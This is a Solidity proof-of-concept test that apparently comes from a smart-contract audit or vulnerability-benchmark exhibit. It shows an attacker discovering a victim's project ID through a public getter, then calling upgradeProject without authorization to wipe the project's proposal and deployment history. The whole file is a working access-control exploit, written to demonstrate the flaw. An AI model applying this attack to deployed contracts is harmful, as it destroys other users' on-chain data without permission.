// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_146_L01_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function _setupVictimProject() internal returns (bytes32 pid, bytes32 depReq) {
        vm.startPrank(victim);
        pid = 0x1111000000000000000000000000000000000000000000000000000000000001;
        blueprint.createProjectIDAndProposalRequest(pid, "recParam", "https://server");
        // solver/worker style deployment request on same project
        depReq = blueprint.createProjectIDAndDeploymentRequest(
            pid, "proposal", "https://server"
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        (bytes32 pid, bytes32 depReq) = _setupVictimProject();

        // sanity: project data intact
        (, bytes32 propId, bytes32[] memory deps) = blueprint.getProjectInfo(pid);
        assertTrue(propId != 0, "no proposal stored");
        assertTrue(deps.length == 1, "no deployment stored");

        // attacker discovers victim's projectId via public getter
        _attacker(attacker);
        vm.prank(attacker);
        bytes32 discovered = blueprint.getLatestUserProjectID(victim);
        assertTrue(discovered == pid, "projectId discovery failed");

        // attacker resets the project without any authorization
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("upgradeProjectNonOwner", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // harmful outcome: proposal/deployment history wiped
        (, bytes32 propIdAfter, bytes32[] memory depsAfter) = blueprint.getProjectInfo(pid);
        assertTrue(propIdAfter == 0, "proposalID not wiped");
        assertTrue(depsAfter.length == 0, "deployment history not wiped");
    }
}
